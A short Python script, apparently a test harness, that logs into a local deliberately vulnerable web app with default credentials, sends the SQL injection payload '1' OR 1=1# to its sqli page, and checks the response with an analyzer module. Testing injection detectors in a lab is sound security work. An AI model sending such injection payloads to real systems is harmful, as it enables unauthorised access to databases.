import requests
from bs4 import BeautifulSoup
from analyzer import analyze

s = requests.Session()
# Login
login_page = s.get("http://localhost:8080/login.php")
soup = BeautifulSoup(login_page.text, "html.parser")
token = soup.find("input", {"name": "user_token"})["value"]
s.post("http://localhost:8080/login.php", data={"username": "admin", "password": "password", "Login": "Login", "user_token": token})

url = "http://localhost:8080/vulnerabilities/sqli/"
base_data = {"id": "1", "Submit": "Submit"}
base_resp = s.get(url, params=base_data)
print("Baseline size:", len(base_resp.text))

payload = "1' OR 1=1#"
data = {"id": payload, "Submit": "Submit"}
resp = s.get(url, params=data)
print("Payload size:", len(resp.text))

result = analyze("SQLi", payload, resp.text, resp.status_code, dict(resp.headers), baseline_text=base_resp.text)
print("Analyzer Confirmed:", result.confirmed)
print("Analyzer Evidence:", result.evidence_snippet)